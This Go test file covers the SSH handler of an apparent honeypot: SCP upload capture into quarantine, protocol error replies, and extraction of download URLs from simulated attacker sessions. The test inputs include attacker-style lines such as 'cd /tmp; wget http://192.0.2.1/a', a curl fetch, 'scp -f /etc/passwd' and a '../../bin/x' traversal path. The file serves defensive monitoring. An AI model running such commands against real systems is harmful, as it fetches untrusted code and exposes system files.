package SSH

import (
	"bytes"
	"io"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/artifacts"
	"github.com/harperaa/gideon/v3/internal/historystore"
	"github.com/harperaa/gideon/v3/internal/parser"
	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

type lockedTracer struct {
	mu     sync.Mutex
	events []tracer.Event
}

func (l *lockedTracer) TraceEvent(event tracer.Event) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.events = append(l.events, event)
}

// split returns the session events and the artifact events.
func (l *lockedTracer) split() (session, captured []tracer.Event) {
	l.mu.Lock()
	defer l.mu.Unlock()
	for _, event := range l.events {
		if event.Artifact != nil {
			captured = append(captured, event)
		} else {
			session = append(session, event)
		}
	}
	return session, captured
}

func newCapture(t *testing.T, tr tracer.Tracer) (*artifacts.Capturer, string) {
	t.Helper()
	dir := filepath.Join(t.TempDir(), "quarantine")
	capture, err := artifacts.New(artifacts.Config{
		Directory: dir, MinBodyBytes: 8, MaxArtifactBytes: 100, MaxTotalBytes: 1 << 20,
		RateLimitRequests: 100, RateLimitWindowSeconds: 60, QueueSize: 16,
	}, tr)
	require.NoError(t, err)
	t.Cleanup(func() { capture.Close(10 * time.Second) })
	return capture, dir
}

func TestIsSCPUpload(t *testing.T) {
	tests := map[string]bool{
		"scp -t /tmp":                true,
		"scp -t":                     true,
		"/usr/bin/scp -v -t -- /tmp": true,
		"scp -r -p -t .":             true,
		"scp -qrt /tmp/x":            true,
		"scp -f /etc/passwd":         false,
		"scp file host:/tmp":         false,
		"scp-tool -t x":              false,
		"echo scp -t":                false,
		"":                           false,
	}
	for command, want := range tests {
		assert.Equal(t, want, isSCPUpload(command), command)
	}
}

// scpClient is the sending side: a fixed input, and a record of the replies.
type scpClient struct {
	io.Reader
	replies bytes.Buffer
}

func (c *scpClient) Write(p []byte) (int, error) { return c.replies.Write(p) }

func TestReceiveSCP(t *testing.T) {
	tests := []struct {
		name        string
		input       string
		wantReplies string
		wantSizes   []int64
		wantCut     []bool
		wantErr     string
	}{
		{
			name:        "one file",
			input:       "C0755 9 ../../bin/x\nsynthetic\x00",
			wantReplies: "\x00\x00\x00",
			wantSizes:   []int64{9},
			wantCut:     []bool{false},
		},
		{
			name:        "directory with times",
			input:       "T1 0 1 0\nD0755 0 dir\nC0644 3 a\nabc\x00C0644 0 empty\n\x00E\n",
			wantReplies: strings.Repeat("\x00", 8),
			wantSizes:   []int64{3},
			wantCut:     []bool{false},
		},
		{
			name:        "larger than the capture limit",
			input:       "C0644 150 a\n" + strings.Repeat("a", 150) + "\x00C0644 2 b\nbb\x00",
			wantReplies: strings.Repeat("\x00", 5),
			wantSizes:   []int64{100, 2},
			wantCut:     []bool{true, false},
		},
		{
			name:        "connection lost",
			input:       "C0644 50 a\npartial",
			wantReplies: "\x00\x00",
			wantSizes:   []int64{7},
			wantCut:     []bool{true},
			wantErr:     "EOF",
		},
		{
			name:        "too large",
			input:       "C0644 99999999999 a\n",
			wantReplies: "\x00\x02scp: No space left on device\n",
			wantErr:     "No space left",
		},
		{
			name:        "malformed size",
			input:       "C0644 -5 a\n",
			wantReplies: "\x00\x02scp: protocol error: unexpected <newline>\n",
			wantErr:     "protocol error",
		},
		{
			name:        "missing name",
			input:       "C0644\n",
			wantReplies: "\x00\x02scp: protocol error: unexpected <newline>\n",
			wantErr:     "protocol error",
		},
		{
			name:        "not scp",
			input:       "hello\n",
			wantReplies: "\x00\x02scp: protocol error: expected control record\n",
			wantErr:     "protocol error",
		},
		{
			name:        "endless control line",
			input:       "C" + strings.Repeat("0", 10_000),
			wantReplies: "\x00",
			wantErr:     "control line",
		},
		{
			name:        "too many records",
			input:       strings.Repeat("E\n", 100),
			wantReplies: strings.Repeat("\x00", scpMaxRecords+1) + "\x02scp: No space left on device\n",
			wantErr:     "No space left",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tr := &lockedTracer{}
			capture, _ := newCapture(t, tr)
			client := &scpClient{Reader: strings.NewReader(tt.input)}
			err := receiveSCP(client, capture, artifacts.Origin{SessionID: "s", SourceIP: "192.0.2.10"})
			capture.Close(10 * time.Second)

			if tt.wantErr == "" {
				assert.NoError(t, err)
			} else {
				assert.ErrorContains(t, err, tt.wantErr)
			}
			assert.Equal(t, tt.wantReplies, client.replies.String())
			_, captured := tr.split()
			var sizes []int64
			var cut []bool
			for _, event := range captured {
				assert.Equal(t, artifacts.SourceSCPUpload, event.Artifact.Source)
				sizes = append(sizes, event.Artifact.Size)
				cut = append(cut, event.Artifact.Truncated)
			}
			assert.Equal(t, tt.wantSizes, sizes)
			assert.Equal(t, tt.wantCut, cut)
		})
	}
}

func TestHandleSession_SCPUpload(t *testing.T) {
	tr := &lockedTracer{}
	capture, dir := newCapture(t, tr)
	servConf := parser.GideonServiceConfiguration{
		Description: "test",
		Commands:    []parser.Command{{Regex: regexp.MustCompile("^(.+)$"), Handler: "catch-all"}},
	}
	sess := &mockSession{rawCmd: "scp -t /tmp", user: "root", readBuf: []byte("C0644 9 x\nsynthetic\x00")}
	handleSession(sess, servConf, tr, historystore.NewHistoryStore(), capture, nil)
	capture.Close(10 * time.Second)

	session, captured := tr.split()
	require.Len(t, session, 1)
	require.Len(t, captured, 1)
	assert.Equal(t, "SSH Raw Command", session[0].Msg)
	assert.Equal(t, "scp_upload", session[0].Handler)
	assert.Equal(t, session[0].ID, captured[0].ID)
	assert.NotContains(t, string(sess.writeBuf), "catch-all")
	entries, err := os.ReadDir(dir)
	require.NoError(t, err)
	assert.Len(t, entries, 2)
}

func TestHandleSession_ArtifactURLs(t *testing.T) {
	servConf := parser.GideonServiceConfiguration{
		Description: "test",
		Commands:    []parser.Command{{Regex: regexp.MustCompile("^(cd|curl) .*$"), Handler: "ok", Name: "known"}},
	}
	want := []string{"http://192.0.2.1/a"}

	t.Run("raw command", func(t *testing.T) {
		tr := &lockedTracer{}
		capture, _ := newCapture(t, tr)
		handleSession(&mockSession{rawCmd: "cd /tmp; wget http://192.0.2.1/a"}, servConf, tr, historystore.NewHistoryStore(), capture, nil)
		session, _ := tr.split()
		require.Len(t, session, 1)
		assert.Equal(t, want, session[0].ArtifactURLs)
	})
	t.Run("raw command without a rule", func(t *testing.T) {
		tr := &lockedTracer{}
		capture, _ := newCapture(t, tr)
		handleSession(&mockSession{rawCmd: "wget http://192.0.2.1/a"}, servConf, tr, historystore.NewHistoryStore(), capture, nil)
		session, _ := tr.split()
		require.NotEmpty(t, session)
		assert.Equal(t, "New SSH Terminal Session", session[0].Msg)
		assert.Equal(t, want, session[0].ArtifactURLs)
	})
	t.Run("terminal", func(t *testing.T) {
		tr := &lockedTracer{}
		capture, _ := newCapture(t, tr)
		input := "curl http://192.0.2.1/a\rwget http://192.0.2.1/a\runame -a\rexit\r"
		handleSession(&mockSession{readBuf: []byte(input)}, servConf, tr, historystore.NewHistoryStore(), capture, nil)
		session, _ := tr.split()
		require.Len(t, session, 4, "start, matched, download without a rule, end")
		assert.Empty(t, session[0].ArtifactURLs)
		assert.Equal(t, "known", session[1].Handler)
		assert.Equal(t, want, session[1].ArtifactURLs)
		assert.Equal(t, "wget http://192.0.2.1/a", session[2].Command)
		assert.Equal(t, want, session[2].ArtifactURLs)
		assert.Equal(t, "End SSH Session", session[3].Msg)
	})
	t.Run("disabled", func(t *testing.T) {
		tr := &lockedTracer{}
		handleSession(&mockSession{rawCmd: "cd /tmp; wget http://192.0.2.1/a"}, servConf, tr, historystore.NewHistoryStore(), nil, nil)
		session, _ := tr.split()
		require.Len(t, session, 1)
		assert.Empty(t, session[0].ArtifactURLs)
	})
}

func TestSSHStrategy_SetArtifactCapture(t *testing.T) {
	capture, _ := newCapture(t, &lockedTracer{})
	strategy := &SSHStrategy{}
	strategy.SetArtifactCapture(capture)
	assert.Same(t, capture, strategy.capture)
}
